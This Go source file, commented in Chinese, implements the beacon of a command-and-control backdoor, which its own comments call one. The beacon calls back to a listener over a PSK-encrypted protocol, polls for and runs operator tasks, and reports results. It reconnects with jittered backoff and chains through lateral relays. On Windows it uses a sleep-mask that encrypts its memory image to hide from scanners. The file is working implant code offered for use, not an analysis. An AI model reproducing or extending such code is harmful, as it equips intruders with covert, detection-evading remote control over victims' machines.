package main

import (
	"context"
	"errors"
	"fmt"
	"log"
	"math/rand"
	"net"
	"sync/atomic"
	"time"

	"xuantong/tcpproto"
)

// beacon 是后门的运行时状态。
type beacon struct {
	cfg  *config
	psk  []byte
	host tcpproto.HostInfo
	// sleep 是当前心跳间隔（秒）。任务在独立执行单元里跑，0x002 会在那里
	// 改写它，主循环同时在读——所以用原子量而不是普通字段。
	sleep  atomic.Int32
	jitter int
	// relays 管理本后门作为横向父级时建立的中继（0xB6 / 0xB7）。
	relays *relayManager
	// plugins 是运行中插件登记表（0xAB 插件治理）。
	//
	// 声明 plugin_ctl_v1 就必须有这张表——它是操作员观测与终止长跑插件的
	// 唯一手段（sdk/spec/beacon-development.md §3.5）。
	plugins *pluginRegistry
}

// errExitRequested 表示收到了 0x001（下线）：结果已回报，进程应当退出。
var errExitRequested = errors.New("收到下线任务")

// newBeacon 校验配置并采集本机信息。
func newBeacon(cfg *config) (*beacon, error) {
	psk, err := tcpproto.ParsePSK(cfg.PSK)
	if err != nil {
		return nil, fmt.Errorf("PSK 非法：%w", err)
	}
	if cfg.ListenerAddr == "" && cfg.Lateral.Role != lateralRoleLeaf {
		return nil, errors.New("listener_addr 不能为空")
	}
	if err := cfg.validateLateral(); err != nil {
		return nil, err
	}
	host, err := buildHostInfo(cfg)
	if err != nil {
		return nil, err
	}
	// 睡眠混淆的堆加密策略与敏感字符串 needles（Windows x64 生效；其它平台空实现）。
	setSleepMaskPolicy(cfg, host.Hostname, host.Username, host.LocalIP)
	sleep := cfg.SleepSeconds
	if sleep <= 0 {
		sleep = defaultSleepSeconds
	}
	b := &beacon{cfg: cfg, psk: psk, host: host, jitter: cfg.JitterPercent,
		relays: newRelayManager(), plugins: newPluginRegistry()}
	b.sleep.Store(int32(sleep))
	return b, nil
}

// sleepSeconds 返回当前心跳间隔。
func (b *beacon) sleepSeconds() int { return int(b.sleep.Load()) }

// setSleep 更新心跳间隔（0x002 在执行单元里调用）。
func (b *beacon) setSleep(secs int) { b.sleep.Store(int32(secs)) }

// runLoop 是回连主循环：连接 → 会话 → 断线退避重连，直到 ctx 取消或收到下线任务。
func (b *beacon) runLoop(ctx context.Context, once bool) error {
	backoff := minBackoff
	for {
		if ctx.Err() != nil {
			return nil
		}
		err := b.runSession(ctx, once)
		switch {
		case err == nil, errors.Is(err, errExitRequested):
			// once 模式或下线任务：正常结束。
			if errors.Is(err, errExitRequested) {
				log.Printf("已执行下线任务，进程退出")
			}
			return nil
		case ctx.Err() != nil:
			return nil
		}
		log.Printf("会话结束（%v），%s 后重连", err, backoff)
		if serr := sleepContext(ctx, jittered(backoff, 20), b.cfg.DisableSleepMask); serr != nil {
			return nil
		}
		backoff *= 2
		if backoff > maxBackoff {
			backoff = maxBackoff
		}
	}
}

// runSession 建立一条连接并跑完握手 + 轮询循环。
//
// 返回 nil 表示正常结束（once 模式领完一条任务），errExitRequested 表示收到
// 下线任务，其它错误表示连接层失败（由 runLoop 退避重连）。
//
// # 主循环的三件事
//
//  1. 回报已执行完的结果（执行单元交回来的）；
//  2. 领任务并**立刻交给执行单元**，主循环不阻塞；
//  3. 队列空时按心跳间隔休眠。
//
// 关键在第 2 点：任务执行期间主循环仍在 POLL，心跳不断。早期实现是「领到
// 任务就同步执行完再继续」，长任务（命令跑几分钟、插件加载）期间链路上一个
// 帧都没有——监听器的会话读超时（在线窗口 + 宽限）会先一步把链路拆掉，
// 结果写不回去，任务永远停在「执行中」，主机在 master 侧被判离线。
func (b *beacon) runSession(ctx context.Context, once bool) error {
	conn, cleanup, err := b.openControlConn(ctx)
	if err != nil {
		return err
	}
	defer cleanup()

	sess, err := b.handshake(conn)
	if err != nil {
		return err
	}
	log.Printf("已上线：会话 %s，监听器 %s", sess.id, b.cfg.ListenerAddr)

	exec := newExecutor(b)
	for {
		if ctx.Err() != nil {
			return nil
		}

		// 1) 先回报已完成的结果：执行单元与主循环解耦，长任务期间也能及时上报。
		if pr, ok := exec.take(); ok {
			if err := b.report(conn, sess, pr.res); err != nil {
				return err
			}
			if pr.exit {
				return errExitRequested
			}
			if once {
				return nil
			}
			continue
		}

		// 2) 领一条任务：交给执行单元，主循环不阻塞（心跳不断）。
		task, err := b.poll(conn, sess)
		if err != nil {
			return err
		}
		if task != nil {
			exec.dispatch(task)
			continue
		}

		// 3) 队列空：once 模式且从未领到任务 → 没有可做的事，退出。
		if once && !exec.dispatchedAny() {
			log.Printf("队列为空，once 模式退出")
			return nil
		}

		// 4) 空队列：按心跳间隔休眠（含抖动），期间可被 ctx 取消。
		//
		// Windows x64 上用睡眠混淆：休眠期间加密自身映像，醒来前解回，
		// 让内存扫描器读不到 Go 代码/配置特征（见 sleepmask_windows_amd64.go）。
		wait := jittered(time.Duration(b.sleepSeconds())*time.Second, b.jitter)
		if wait < pollIntervalFloor {
			wait = pollIntervalFloor
		}
		if err := sleepContext(ctx, wait, b.cfg.DisableSleepMask); err != nil {
			return nil
		}
	}
}

// openControlConn 建立控制面连接。
//
// 叶子（role=leaf）的控制面跑在横向链路的 stream 0 上：链路断开时控制面自然
// 断开，主循环退避重连时重新建链。直连后门走 TCP，与横向无关。
//
// cleanup 负责收尾：直连时关连接，叶子时关**整条链路**。
func (b *beacon) openControlConn(ctx context.Context) (net.Conn, func(), error) {
	if b.cfg.Lateral.Role == lateralRoleLeaf {
		return b.lateralLeafConn(ctx)
	}
	dialer := net.Dialer{Timeout: dialTimeout}
	conn, err := dialer.DialContext(ctx, "tcp", b.cfg.ListenerAddr)
	if err != nil {
		return nil, nil, fmt.Errorf("连接监听器 %s 失败：%w", b.cfg.ListenerAddr, err)
	}
	return conn, func() { _ = conn.Close() }, nil
}

// session 是握手之后的会话状态。
type session struct {
	id   string
	wire *tcpproto.Session
}

// handshake 完成 HELLO / HELLO_ACK 与密钥派生。
func (b *beacon) handshake(conn net.Conn) (*session, error) {
	if err := conn.SetDeadline(time.Now().Add(handshakeTimeout)); err != nil {
		return nil, err
	}
	infoJSON, err := tcpproto.MarshalHostInfo(b.host)
	if err != nil {
		return nil, fmt.Errorf("序列化主机信息失败：%w", err)
	}
	hello, err := tcpproto.NewHello(b.host.BeaconID, b.host.Caps, infoJSON, time.Now())
	if err != nil {
		return nil, err
	}
	body, err := hello.Encode(b.psk)
	if err != nil {
		return nil, err
	}
	if err := tcpproto.WritePlainFrame(conn, tcpproto.FrameHello, body); err != nil {
		return nil, fmt.Errorf("发送 HELLO 失败：%w", err)
	}
	typ, ackBody, err := tcpproto.ReadPlainFrame(conn)
	if err != nil {
		return nil, fmt.Errorf("读取 HELLO_ACK 失败：%w", err)
	}
	if typ == tcpproto.FrameError {
		pe, derr := tcpproto.DecodeProtoError(ackBody)
		if derr != nil {
			return nil, fmt.Errorf("监听器拒绝接入（错误帧无法解析）")
		}
		return nil, fmt.Errorf("监听器拒绝接入（code=%d）：%s", pe.Code, pe.Msg)
	}
	if typ != tcpproto.FrameHelloAck {
		return nil, fmt.Errorf("期望 HELLO_ACK，实际 %s", typ)
	}
	ack, err := tcpproto.ParseHelloAck(b.psk, hello.NonceC, ackBody)
	if err != nil {
		return nil, err
	}
	if !tcpproto.ValidTimestamp(ack.TS, time.Now()) {
		return nil, fmt.Errorf("监听器应答时间戳超出窗口（%d）", ack.TS)
	}
	wire, err := tcpproto.NewSessionKeys(b.psk, hello.NonceC, ack.NonceS, tcpproto.SideBeacon)
	if err != nil {
		return nil, err
	}
	_ = conn.SetDeadline(time.Time{})
	return &session{id: ack.SessionID, wire: wire}, nil
}

// pollTimeout 是单次 POLL 往返的上限：监听器是本地进程，超时说明链路已坏。
const pollTimeout = 30 * time.Second

// poll 领一条任务；没有任务返回 (nil, nil)。
func (b *beacon) poll(conn net.Conn, sess *session) (*tcpproto.Task, error) {
	body, err := tcpproto.Poll{BeaconID: b.host.BeaconID, Sleep: uint16(b.sleepSeconds())}.Encode()
	if err != nil {
		return nil, err
	}
	if err := conn.SetDeadline(time.Now().Add(pollTimeout)); err != nil {
		return nil, err
	}
	if err := sess.wire.Write(conn, tcpproto.FramePoll, body); err != nil {
		return nil, fmt.Errorf("发送 POLL 失败：%w", err)
	}
	typ, payload, err := sess.wire.Read(conn, false)
	if err != nil {
		return nil, fmt.Errorf("读取 POLL_ACK 失败：%w", err)
	}
	if typ == tcpproto.FrameSessionError {
		// 监听器用加密错误帧报告了协议级问题：把它带出去，别只说一句
		// 「帧类型不对」。
		pe, derr := tcpproto.ReadError(payload)
		if derr == nil {
			return nil, fmt.Errorf("监听器报告错误（code=%d）：%s", pe.Code, pe.Msg)
		}
		return nil, fmt.Errorf("监听器报告错误（错误帧非法）")
	}
	if typ != tcpproto.FramePollAck {
		return nil, fmt.Errorf("期望 POLL_ACK，实际 %s", typ)
	}
	ack, err := tcpproto.DecodePollAck(payload)
	if err != nil {
		return nil, fmt.Errorf("解析 POLL_ACK 失败：%w", err)
	}
	return ack.Task, nil
}

// report 回报任务结果并等待回执（回执不匹配视为链路异常，交由重连处理）。
//
// 回报前先按单帧上限裁剪结果：帧层只报错不截断，一条发不出去的结果会让
// 任务永远停在「执行中」并永久占用队列槽位——那比截断更糟。
func (b *beacon) report(conn net.Conn, sess *session, res tcpproto.Result) error {
	res.FitToBudget()
	body, err := res.Encode()
	if err != nil {
		return fmt.Errorf("编码结果失败：%w", err)
	}
	if err := conn.SetDeadline(time.Now().Add(pollTimeout)); err != nil {
		return err
	}
	if err := sess.wire.Write(conn, tcpproto.FrameResult, body); err != nil {
		return fmt.Errorf("发送 RESULT 失败：%w", err)
	}
	typ, payload, err := sess.wire.Read(conn, false)
	if err != nil {
		return fmt.Errorf("读取 RESULT_ACK 失败：%w", err)
	}
	if typ != tcpproto.FrameResultAck {
		return fmt.Errorf("期望 RESULT_ACK，实际 %s", typ)
	}
	ack, err := tcpproto.DecodeResultAck(payload)
	if err != nil {
		return fmt.Errorf("解析 RESULT_ACK 失败：%w", err)
	}
	if ack.Code != 0 {
		// 监听器没有接收该结果（令牌不匹配 / 任务已被清空）：如实记录，不重试。
		log.Printf("结果未被接收：任务 %s，code=%d", ack.TaskID, ack.Code)
	}
	return nil
}

// jittered 给时长加上 ±pct% 的随机抖动（pct=0 时原样返回）。
//
// 大量主机同时上线时，抖动能把轮询高峰摊开，避免监听器在同一秒被压垮。
func jittered(d time.Duration, pct int) time.Duration {
	if pct <= 0 || d <= 0 {
		return d
	}
	if pct > maxJitterPercent {
		pct = maxJitterPercent
	}
	delta := int64(d) * int64(pct) / 100
	if delta <= 0 {
		return d
	}
	offset := rand.Int63n(2*delta+1) - delta
	out := d + time.Duration(offset)
	if out < 0 {
		return d
	}
	return out
}
